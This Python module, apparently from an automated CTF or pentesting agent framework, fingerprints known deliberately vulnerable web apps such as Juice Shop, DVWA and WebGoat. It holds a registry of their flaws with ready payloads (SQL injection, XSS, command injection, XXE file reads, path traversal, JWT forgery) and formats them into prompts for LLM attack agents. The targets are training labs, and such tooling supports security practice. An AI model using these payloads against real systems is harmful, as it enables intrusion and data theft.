"""
Target Intelligence — Fingerprint known CTF targets and inject structured vulnerability maps.

Instead of blindly scanning, agents get told exactly where the vulns are on known targets.
For unknown targets, falls back to web research (see web_researcher.py).
"""
import logging
import re
from dataclasses import dataclass, field
from typing import Any, Dict, List, Optional, Set

logger = logging.getLogger(__name__)


# ── Data Structures ──────────────────────────────────────────

@dataclass
class VulnerabilityIntel:
    """A known vulnerability on a specific target."""
    vuln_type: str          # sqli, xss, idor, ssrf, xxe, etc.
    endpoint: str           # /rest/products/search
    method: str             # GET, POST
    parameter: str          # q, email, etc.
    severity: str           # critical, high, medium, low
    payload_hint: str       # Example payload to try
    verification: str       # How to confirm exploitation
    dom_selector: Optional[str] = None   # CSS selector for browser agents
    requires_auth: bool = False          # Needs a session first
    owasp_category: str = ""             # A01, A03, etc.
    roles: List[str] = field(default_factory=list)  # Which agent roles should use this


# ── Role Mapping ─────────────────────────────────────────────

VULN_TYPE_TO_ROLES = {
    "sqli": ["INJECTION", "INPUT_VALIDATOR", "API_FUZZER"],
    "xss": ["XSS_SPECIALIST", "INPUT_VALIDATOR"],
    "xss_reflected": ["XSS_SPECIALIST", "INPUT_VALIDATOR"],
    "xss_stored": ["XSS_SPECIALIST", "INPUT_VALIDATOR"],
    "xss_dom": ["XSS_SPECIALIST", "INPUT_VALIDATOR"],
    "idor": ["IDOR_HUNTER", "API_HUNTER"],
    "broken_access_control": ["IDOR_HUNTER", "PRIV_ESCALATION", "API_HUNTER"],
    "auth": ["AUTH_LOGIN", "AUTH_SESSION"],
    "session": ["SESSION_ANALYST", "AUTH_SESSION"],
    "command_injection": ["INJECTION", "INPUT_VALIDATOR"],
    "ssrf": ["API_FUZZER", "INJECTION"],
    "xxe": ["API_FUZZER", "FILE_UPLOAD"],
    "file_upload": ["FILE_UPLOAD"],
    "csrf": ["SESSION_ANALYST", "BUSINESS_LOGIC"],
    "deserialization": ["API_FUZZER", "INJECTION"],
    "info_disclosure": ["RECON", "INFRASTRUCTURE"],
    "security_misconfiguration": ["INFRASTRUCTURE", "RECON"],
    "sensitive_data_exposure": ["RECON", "INFRASTRUCTURE"],
    "directory": ["RECON", "INFRASTRUCTURE"],
    "username_enumeration": ["AUTH_LOGIN", "RECON"],
}


# ── Fingerprinting ───────────────────────────────────────────

FINGERPRINTS = {
    "juice-shop": {
        "indicators": ["OWASP Juice Shop", "juice-shop", "Bkimminich", "bkimminich"],
        "url_patterns": ["/api/Challenges", "/rest/products", "/rest/user/login"],
    },
    "dvwa": {
        "indicators": ["Damn Vulnerable Web Application", "DVWA", "dvwa"],
        "url_patterns": ["/vulnerabilities/", "/setup.php"],
    },
    "bwapp": {
        "indicators": ["bWAPP", "bee-box", "buggy web application"],
        "url_patterns": ["/bWAPP/", "/portal.php"],
    },
    "webgoat": {
        "indicators": ["WebGoat", "OWASP WebGoat"],
        "url_patterns": ["/WebGoat/"],
    },
    "hackazon": {
        "indicators": ["Hackazon"],
        "url_patterns": ["/user/login"],
    },
    "mutillidae": {
        "indicators": ["Mutillidae", "OWASP Mutillidae"],
        "url_patterns": ["/mutillidae/"],
    },
    "vampi": {
        "indicators": ["VAmPI", "Vulnerable API"],
        "url_patterns": ["/createdb"],
    },
    "dvga": {
        "indicators": ["Damn Vulnerable GraphQL", "DVGA"],
        "url_patterns": ["/graphql"],
    },
    "micro-cms": {
        "indicators": ["Micro-CMS", "micro-cms", "scripts are not"],
        "url_patterns": ["/page/create", "/page/edit/1"],
    },
    "postbook": {
        "indicators": ["Postbook", "postbook", "write and publish your own posts"],
        "url_patterns": ["/index.php?page=sign_in.php", "/index.php?page=home.php"],
    },
    "encrypted-pastebin": {
        "indicators": ["Encrypted Pastebin", "military-grade 128-bit AES"],
        "url_patterns": [],
    },
}


async def fingerprint_target(base_url: str) -> Optional[str]:
    """Detect which known CTF target this is from HTTP response content."""
    import httpx

    try:
        async with httpx.AsyncClient(timeout=10.0, verify=False, follow_redirects=True) as client:
            resp = await client.get(base_url)
            body = resp.text[:10000]  # Only check first 10KB

            for target_id, fp in FINGERPRINTS.items():
                # Check body content for indicators
                for indicator in fp["indicators"]:
                    if indicator.lower() in body.lower():
                        logger.info("Fingerprinted %s as '%s' (matched indicator: %s)", base_url, target_id, indicator)
                        return target_id

            # Also try known URL patterns — but VERIFY body contains indicators
            # to prevent SPA false positives (SPAs return 200 for all paths)
            for target_id, fp in FINGERPRINTS.items():
                for pattern in fp.get("url_patterns", []):
                    try:
                        probe = await client.get(f"{base_url.rstrip('/')}{pattern}", timeout=5.0)
                        if probe.status_code < 404:
                            probe_body = probe.text[:5000].lower()
                            if any(ind.lower() in probe_body for ind in fp["indicators"]):
                                logger.info("Fingerprinted %s as '%s' (URL pattern %s + body indicator)", base_url, target_id, pattern)
                                return target_id
                            else:
                                logger.debug("URL pattern %s matched on %s (status %d) but body has no indicators — SPA false positive", pattern, base_url, probe.status_code)
                    except Exception:
                        continue

    except Exception as e:
        logger.warning("Fingerprinting failed for %s: %s", base_url, e)

    return None


# ── Intelligence Registry ────────────────────────────────────

INTELLIGENCE_REGISTRY: Dict[str, List[VulnerabilityIntel]] = {
    "juice-shop": [
        # ── A03: Injection (SQLi) ──
        VulnerabilityIntel(
            vuln_type="sqli", endpoint="/rest/products/search", method="GET",
            parameter="q", severity="high", owasp_category="A03",
            payload_hint="')) OR 1=1--",
            dom_selector="input[aria-label='Search']",
            verification="Response contains all products instead of filtered results",
        ),
        VulnerabilityIntel(
            vuln_type="sqli", endpoint="/rest/user/login", method="POST",
            parameter="email", severity="critical", owasp_category="A03",
            payload_hint="' OR 1=1--",
            dom_selector="#email",
            verification="Login succeeds as admin without valid password",
        ),
        # ── A03: Injection (XSS) ──
        VulnerabilityIntel(
            vuln_type="xss_reflected", endpoint="/#/search", method="GET",
            parameter="q", severity="medium", owasp_category="A03",
            payload_hint="<iframe src='javascript:alert(`xss`)'>",
            dom_selector="input[aria-label='Search']",
            verification="Script tag renders and executes in DOM",
        ),
        VulnerabilityIntel(
            vuln_type="xss_dom", endpoint="/#/track-result", method="GET",
            parameter="id", severity="medium", owasp_category="A03",
            payload_hint="<iframe src='javascript:alert(`xss`)'>",
            dom_selector="input[aria-label='Order ID']",
            verification="Payload renders in order tracking results",
        ),
        VulnerabilityIntel(
            vuln_type="xss_stored", endpoint="/api/Users", method="POST",
            parameter="email", severity="medium", owasp_category="A03",
            payload_hint='<script>alert("xss")</script>@juice.sh',
            verification="XSS fires when admin views user list",
            requires_auth=False,
        ),
        VulnerabilityIntel(
            vuln_type="xss_stored", endpoint="/api/Feedbacks", method="POST",
            parameter="comment", severity="medium", owasp_category="A03",
            payload_hint='<<script>Foo</script>iframe src="javascript:alert(`xss`)">',
            verification="XSS executes when feedback is displayed on admin page",
        ),
        VulnerabilityIntel(
            vuln_type="xss_stored", endpoint="/rest/products/reviews", method="PUT",
            parameter="message", severity="medium", owasp_category="A03",
            payload_hint='<img src=x onerror=alert("xss")>',
            verification="XSS renders in product review display",
            requires_auth=True,
        ),
        # ── A03: Injection (Command Injection) ──
        VulnerabilityIntel(
            vuln_type="command_injection", endpoint="/rest/chatbot/respond", method="POST",
            parameter="query", severity="critical", owasp_category="A03",
            payload_hint="process.mainModule.require('child_process').exec('id')",
            verification="Server executes OS command, returns output or timing confirms",
            requires_auth=True,
        ),
        # ── A01: Broken Access Control (IDOR) ──
        VulnerabilityIntel(
            vuln_type="idor", endpoint="/rest/basket/{id}", method="GET",
            parameter="id", severity="high", owasp_category="A01",
            payload_hint="Change basket ID from your own to another user's (e.g., /rest/basket/2)",
            verification="Response shows another user's basket contents",
            requires_auth=True,
        ),
        VulnerabilityIntel(
            vuln_type="broken_access_control", endpoint="/api/Users", method="POST",
            parameter="role", severity="high", owasp_category="A01",
            payload_hint='POST with {"email":"x@x.com","password":"123","role":"admin"}',
            verification="New user created with admin role (mass assignment)",
        ),
        VulnerabilityIntel(
            vuln_type="broken_access_control", endpoint="/rest/products/reviews", method="PATCH",
            parameter="id", severity="medium", owasp_category="A01",
            payload_hint="PATCH /rest/products/reviews with another user's review ID",
            verification="Can edit review belonging to another user",
            requires_auth=True,
        ),
        VulnerabilityIntel(
            vuln_type="broken_access_control", endpoint="/api/Feedbacks/{id}", method="DELETE",
            parameter="id", severity="medium", owasp_category="A01",
            payload_hint="DELETE /api/Feedbacks/1 (delete another user's feedback)",
            verification="Feedback deleted successfully (200 response)",
            requires_auth=True,
        ),
        VulnerabilityIntel(
            vuln_type="broken_access_control", endpoint="/rest/deluxe-membership", method="POST",
            parameter="paymentMode", severity="medium", owasp_category="A01",
            payload_hint='POST with paymentMode="" (empty payment)',
            verification="Deluxe membership granted without payment",
            requires_auth=True,
        ),
        # ── A01: Broken Access Control (Directory/Files) ──
        VulnerabilityIntel(
            vuln_type="directory", endpoint="/ftp", method="GET",
            parameter="", severity="medium", owasp_category="A01",
            payload_hint="Browse to /ftp directly",
            verification="Directory listing shows confidential files (acquisitions.md, etc.)",
        ),
        VulnerabilityIntel(
            vuln_type="directory", endpoint="/ftp/acquisitions.md", method="GET",
            parameter="", severity="high", owasp_category="A01",
            payload_hint="GET /ftp/acquisitions.md",
            verification="Confidential acquisition document content is returned",
        ),
        VulnerabilityIntel(
            vuln_type="broken_access_control", endpoint="/profile/image/upload", method="POST",
            parameter="filename", severity="medium", owasp_category="A01",
            payload_hint="Upload with filename=../../etc/passwd (path traversal)",
            verification="File written to arbitrary path on server",
            requires_auth=True,
        ),
        # ── A02: Cryptographic Failures ──
        VulnerabilityIntel(
            vuln_type="sensitive_data_exposure", endpoint="/rest/user/change-password", method="GET",
            parameter="current,new,repeat", severity="high", owasp_category="A02",
            payload_hint="GET /rest/user/change-password?new=admin123&repeat=admin123 (no current password needed)",
            verification="Password changed without knowing current password",
            requires_auth=True,
        ),
        VulnerabilityIntel(
            vuln_type="info_disclosure", endpoint="/encryptionkeys", method="GET",
            parameter="", severity="critical", owasp_category="A02",
            payload_hint="GET /encryptionkeys",
            verification="Encryption keys directory listing returned",
        ),
        VulnerabilityIntel(
            vuln_type="info_disclosure", endpoint="/main.js", method="GET",
            parameter="", severity="low", owasp_category="A02",
            payload_hint="GET /main.js then search for 'admin@' or 'password'",
            verification="JavaScript source contains hardcoded credentials or API keys",
        ),
        # ── A05: Security Misconfiguration ──
        VulnerabilityIntel(
            vuln_type="security_misconfiguration", endpoint="/api-docs", method="GET",
            parameter="", severity="low", owasp_category="A05",
            payload_hint="GET /api-docs",
            verification="Swagger API documentation is publicly accessible",
        ),
        VulnerabilityIntel(
            vuln_type="security_misconfiguration", endpoint="/metrics", method="GET",
            parameter="", severity="medium", owasp_category="A05",
            payload_hint="GET /metrics",
            verification="Prometheus metrics endpoint exposes internal data",
        ),
        VulnerabilityIntel(
            vuln_type="info_disclosure", endpoint="/rest/admin/application-configuration", method="GET",
            parameter="", severity="high", owasp_category="A05",
            payload_hint="GET /rest/admin/application-configuration",
            verification="Application configuration including secrets is returned",
        ),
        VulnerabilityIntel(
            vuln_type="info_disclosure", endpoint="/support/logs", method="GET",
            parameter="", severity="medium", owasp_category="A09",
            payload_hint="GET /support/logs",
            verification="Application logs accessible without authentication",
        ),
        # ── A07: Authentication Failures ──
        VulnerabilityIntel(
            vuln_type="auth", endpoint="/rest/user/login", method="POST",
            parameter="email,password", severity="medium", owasp_category="A07",
            payload_hint='{"email":"admin@juice-sh.op","password":"admin123"}',
            dom_selector="#email",
            verification="Login succeeds with weak/default credentials",
        ),
        VulnerabilityIntel(
            vuln_type="auth", endpoint="/rest/user/reset-password", method="POST",
            parameter="email,answer", severity="high", owasp_category="A07",
            payload_hint='{"email":"admin@juice-sh.op","answer":"Samuel","new":"hacked","repeat":"hacked"}',
            verification="Password reset succeeds with guessable security answer",
        ),
        VulnerabilityIntel(
            vuln_type="session", endpoint="/rest/user/whoami", method="GET",
            parameter="Authorization", severity="medium", owasp_category="A07",
            payload_hint="Decode JWT, change payload, re-sign with none algorithm",
            verification="Modified JWT accepted, session hijacked",
            requires_auth=True,
        ),
        VulnerabilityIntel(
            vuln_type="username_enumeration", endpoint="/rest/user/login", method="POST",
            parameter="email", severity="low", owasp_category="A07",
            payload_hint='{"email":"admin@juice-sh.op","password":"wrong"}',
            verification="Different error message for valid vs invalid email",
        ),
        # ── A08: Data Integrity ──
        VulnerabilityIntel(
            vuln_type="deserialization", endpoint="/rest/user/login", method="POST",
            parameter="Authorization", severity="critical", owasp_category="A08",
            payload_hint='Forge JWT with algorithm "none" — set header alg to "none", remove signature',
            verification="Forged JWT accepted by server",
        ),
        # ── A10: SSRF ──
        VulnerabilityIntel(
            vuln_type="ssrf", endpoint="/profile/image/url", method="POST",
            parameter="imageUrl", severity="medium", owasp_category="A10",
            payload_hint="http://localhost:3000/rest/admin/application-configuration",
            verification="Internal endpoint content returned via profile image",
            requires_auth=True,
        ),
        # ── File Upload ──
        VulnerabilityIntel(
            vuln_type="file_upload", endpoint="/file-upload", method="POST",
            parameter="file", severity="high", owasp_category="A04",
            payload_hint="Upload .php or .exe file (no extension restriction)",
            verification="Dangerous file type accepted and stored",
            requires_auth=True,
        ),
        VulnerabilityIntel(
            vuln_type="xxe", endpoint="/api/Complaints", method="POST",
            parameter="file", severity="high", owasp_category="A05",
            payload_hint='Upload XML with <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>',
            verification="Server-side file content returned in response",
            requires_auth=True,
        ),
        # ── Other ──
        VulnerabilityIntel(
            vuln_type="csrf", endpoint="/profile", method="POST",
            parameter="username", severity="medium", owasp_category="A01",
            payload_hint="Profile update has no CSRF token — craft cross-site form",
            verification="Profile updated from cross-origin request",
            requires_auth=True,
        ),
        VulnerabilityIntel(
            vuln_type="info_disclosure", endpoint="/robots.txt", method="GET",
            parameter="", severity="info", owasp_category="A05",
            payload_hint="GET /robots.txt",
            verification="Reveals hidden endpoints like /ftp",
        ),
    ],

    "dvwa": [
        VulnerabilityIntel(
            vuln_type="sqli", endpoint="/vulnerabilities/sqli/", method="GET",
            parameter="id", severity="high", owasp_category="A03",
            payload_hint="1' OR '1'='1",
            dom_selector="#id",
            verification="All user records returned",
            requires_auth=True,
        ),
        VulnerabilityIntel(
            vuln_type="xss_reflected", endpoint="/vulnerabilities/xss_r/", method="GET",
            parameter="name", severity="medium", owasp_category="A03",
            payload_hint="<script>alert('XSS')</script>",
            dom_selector="input[name='name']",
            verification="Alert box fires",
            requires_auth=True,
        ),
        VulnerabilityIntel(
            vuln_type="xss_stored", endpoint="/vulnerabilities/xss_s/", method="POST",
            parameter="mtxMessage", severity="medium", owasp_category="A03",
            payload_hint="<script>alert('XSS')</script>",
            dom_selector="textarea[name='mtxMessage']",
            verification="Script persists and fires on page reload",
            requires_auth=True,
        ),
        VulnerabilityIntel(
            vuln_type="command_injection", endpoint="/vulnerabilities/exec/", method="POST",
            parameter="ip", severity="critical", owasp_category="A03",
            payload_hint="127.0.0.1; id",
            dom_selector="input[name='ip']",
            verification="OS command output appended to ping result",
            requires_auth=True,
        ),
        VulnerabilityIntel(
            vuln_type="file_upload", endpoint="/vulnerabilities/upload/", method="POST",
            parameter="uploaded", severity="high", owasp_category="A04",
            payload_hint="Upload PHP shell",
            verification="PHP file uploaded and accessible",
            requires_auth=True,
        ),
        VulnerabilityIntel(
            vuln_type="auth", endpoint="/login.php", method="POST",
            parameter="username,password", severity="medium", owasp_category="A07",
            payload_hint='username=admin&password=password',
            dom_selector="input[name='username']",
            verification="Default credentials accepted",
        ),
    ],

    "bwapp": [
        VulnerabilityIntel(
            vuln_type="sqli", endpoint="/sqli_1.php", method="GET",
            parameter="title", severity="high", owasp_category="A03",
            payload_hint="' OR 1=1#",
            verification="All movie records returned",
            requires_auth=True,
        ),
        VulnerabilityIntel(
            vuln_type="xss_reflected", endpoint="/xss_get.php", method="GET",
            parameter="firstname", severity="medium", owasp_category="A03",
            payload_hint="<script>alert('XSS')</script>",
            verification="Script executes in response",
            requires_auth=True,
        ),
        VulnerabilityIntel(
            vuln_type="command_injection", endpoint="/commandi.php", method="POST",
            parameter="target", severity="critical", owasp_category="A03",
            payload_hint="127.0.0.1;id",
            verification="OS command output returned",
            requires_auth=True,
        ),
        VulnerabilityIntel(
            vuln_type="auth", endpoint="/login.php", method="POST",
            parameter="login,password", severity="medium", owasp_category="A07",
            payload_hint="login=bee&password=bug",
            verification="Default credentials accepted",
        ),
    ],

    "micro-cms": [
        # ── IDOR: Edit endpoint bypasses view access control ──
        VulnerabilityIntel(
            vuln_type="idor", endpoint="/page/edit/{id}", method="GET",
            parameter="id", severity="high", owasp_category="A01",
            payload_hint="Enumerate page IDs (1-20). Some pages return 403 on /page/{id} but /page/edit/{id} is accessible — broken access control on edit vs view",
            verification="Edit form loads for a page that returns 403 Forbidden on the view endpoint",
            dom_selector="input[name='title']",
            roles=["IDOR_HUNTER", "API_HUNTER", "BROWSE_OPERATOR"],
        ),
        # ── SQLi: Edit endpoint ID parameter is injectable ──
        VulnerabilityIntel(
            vuln_type="sqli", endpoint="/page/edit/{id}", method="GET",
            parameter="id", severity="critical", owasp_category="A03",
            payload_hint="Navigate to /page/edit/1' OR 1=1-- (inject in URL path, not form field)",
            verification="Response contains SQL error or flag content instead of normal edit form",
            roles=["INJECTION", "INPUT_VALIDATOR"],
        ),
        # ── Stored XSS: Title field unescaped on homepage listing ──
        VulnerabilityIntel(
            vuln_type="xss_stored", endpoint="/page/edit/{id}", method="POST",
            parameter="title", severity="high", owasp_category="A03",
            payload_hint='Set title to: <script>alert(document.cookie)</script> — title is HTML-escaped on the page view BUT NOT on the homepage listing',
            verification="Navigate to homepage (/) after saving — script tag renders and executes in the page list",
            dom_selector="input[name='title']",
            roles=["XSS_SPECIALIST", "INPUT_VALIDATOR"],
        ),
        # ── XSS Filter Bypass: Body filters <script> but not event handlers ──
        VulnerabilityIntel(
            vuln_type="xss_stored", endpoint="/page/edit/{id}", method="POST",
            parameter="body", severity="high", owasp_category="A03",
            payload_hint='Body field strips <script> tags. Bypass with event handlers: <button onclick="alert(1)">click</button> or <img src=x onerror="alert(1)"> or <svg onload="alert(1)">',
            verification="Event handler payload renders in page view and executes on interaction or load",
            dom_selector="textarea[name='body']",
            roles=["XSS_SPECIALIST", "INPUT_VALIDATOR"],
        ),
    ],

    "postbook": [
        # ── Broken Authentication: Cookie is MD5(user_id) ──
        VulnerabilityIntel(
            vuln_type="auth", endpoint="/index.php?page=sign_in.php", method="POST",
            parameter="cookie:id", severity="critical", owasp_category="A07",
            payload_hint="Session cookie 'id' = MD5(user_id). Set cookie to MD5('1')=c4ca4238a0b923820dcc509a6f75849b to impersonate admin",
            verification="Page shows admin's posts, private diary entries, and edit/delete controls",
        ),
        # ── IDOR: View private posts ──
        VulnerabilityIntel(
            vuln_type="idor", endpoint="/index.php?page=view.php&id={id}", method="GET",
            parameter="id", severity="high", owasp_category="A01",
            payload_hint="Access /view.php&id=2 (admin's private diary post) as a regular user",
            verification="Private post content is displayed — 'Dear diary...' visible to unauthorized user",
            requires_auth=True,
        ),
        # ── Mass Assignment: Hidden user_id in create form ──
        VulnerabilityIntel(
            vuln_type="broken_access_control", endpoint="/index.php?page=create.php", method="POST",
            parameter="user_id", severity="high", owasp_category="A04",
            payload_hint="Change hidden field user_id from your ID to 1 (admin) when creating a post",
            verification="New post is attributed to admin instead of the authenticated user",
            requires_auth=True,
        ),
        # ── IDOR: Edit other users' posts ──
        VulnerabilityIntel(
            vuln_type="idor", endpoint="/index.php?page=edit.php&id={id}", method="POST",
            parameter="id", severity="high", owasp_category="A01",
            payload_hint="Navigate to /edit.php&id=1 (admin's post) as a regular user and submit changes",
            verification="Admin's post content is modified by the unauthorized user",
            requires_auth=True,
        ),
        # ── IDOR: Delete other users' posts (MD5-obfuscated ID) ──
        VulnerabilityIntel(
            vuln_type="idor", endpoint="/index.php?page=delete.php&id={md5_id}", method="GET",
            parameter="id", severity="high", owasp_category="A01",
            payload_hint="Delete URL uses MD5(post_id) as obfuscation: /delete.php&id=c4ca4238a0b923820dcc509a6f75849b deletes post 1. Compute MD5 of sequential IDs to delete any post",
            verification="Post disappears from the timeline after visiting the delete URL",
            requires_auth=True,
        ),
        # ── Weak Credentials ──
        VulnerabilityIntel(
            vuln_type="auth", endpoint="/index.php?page=sign_in.php", method="POST",
            parameter="username,password", severity="medium", owasp_category="A07",
            payload_hint="Pre-existing 'user' account has password='password'. Try common weak passwords on all accounts",
            verification="Login succeeds with guessed credentials",
        ),
    ],

    "encrypted-pastebin": [
        # ── Information Disclosure: Detailed error tracebacks ──
        VulnerabilityIntel(
            vuln_type="info_disclosure", endpoint="/?post={ciphertext}", method="GET",
            parameter="post", severity="medium", owasp_category="A05",
            payload_hint="Flip any byte in the ciphertext — the server returns full Python tracebacks revealing: Python version, file paths, library versions, and the decryption pipeline (decryptLink → unpad → json.loads)",
            verification="Traceback with source file paths and function names is displayed",
        ),
        # ── Padding Oracle: AES-CBC with distinguishable errors ──
        VulnerabilityIntel(
            vuln_type="broken_access_control", endpoint="/?post={ciphertext}", method="GET",
            parameter="post", severity="critical", owasp_category="A02",
            payload_hint="Modify the second-to-last block bytes. PaddingException = bad padding, ValueError = valid padding but bad JSON. This 2-state oracle allows full decryption via padding oracle attack (256 requests/byte × 16 bytes/block)",
            verification="Can distinguish PaddingException from ValueError/UnicodeDecodeError — confirms padding oracle. Decrypted plaintext reveals JSON structure of all pastes",
        ),
    ],

    "webgoat": [
        VulnerabilityIntel(
            vuln_type="sqli", endpoint="/WebGoat/SqlInjection/attack5a", method="POST",
            parameter="account", severity="high", owasp_category="A03",
            payload_hint="' OR '1'='1",
            verification="Unauthorized data returned",
            requires_auth=True,
        ),
        VulnerabilityIntel(
            vuln_type="xss_reflected", endpoint="/WebGoat/CrossSiteScripting/attack5a", method="GET",
            parameter="field1", severity="medium", owasp_category="A03",
            payload_hint="<script>alert('XSS')</script>",
            verification="Script fires in response",
            requires_auth=True,
        ),
        VulnerabilityIntel(
            vuln_type="xxe", endpoint="/WebGoat/xxe/simple", method="POST",
            parameter="body", severity="high", owasp_category="A05",
            payload_hint='<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><comment><text>&xxe;</text></comment>',
            verification="File content returned in response",
            requires_auth=True,
        ),
    ],
}


def get_intelligence(target_id: str, role: str = None) -> List[VulnerabilityIntel]:
    """Get vulnerability intelligence for a target, optionally filtered by agent role."""
    intel = INTELLIGENCE_REGISTRY.get(target_id, [])
    if not intel:
        return []

    if not role:
        return intel

    # Filter to vulns relevant to this role
    filtered = []
    for v in intel:
        # Check explicit role assignment
        if v.roles and role in v.roles:
            filtered.append(v)
            continue
        # Check vuln_type to role mapping
        matching_roles = VULN_TYPE_TO_ROLES.get(v.vuln_type, [])
        if role in matching_roles:
            filtered.append(v)
            continue
        # RECON and COORDINATOR get everything
        if role in ("RECON", "COORDINATOR"):
            filtered.append(v)

    return filtered


def format_intelligence_for_prompt(intel: List[VulnerabilityIntel], max_items: int = 15) -> str:
    """Format intelligence as compact text for LLM prompt injection."""
    if not intel:
        return ""

    lines = ["## KNOWN VULNERABILITIES (from intelligence database — test these!)"]

    for i, v in enumerate(intel[:max_items]):
        auth_tag = " [AUTH REQUIRED]" if v.requires_auth else ""
        selector_tag = f" | selector: {v.dom_selector}" if v.dom_selector else ""
        lines.append(
            f"{i+1}. [{v.severity.upper()}] {v.vuln_type} @ {v.method} {v.endpoint} "
            f"param={v.parameter}{auth_tag}"
        )
        lines.append(f"   Payload: {v.payload_hint}")
        lines.append(f"   Verify: {v.verification}{selector_tag}")

    if len(intel) > max_items:
        lines.append(f"... and {len(intel) - max_items} more known vulnerabilities")

    return "\n".join(lines)
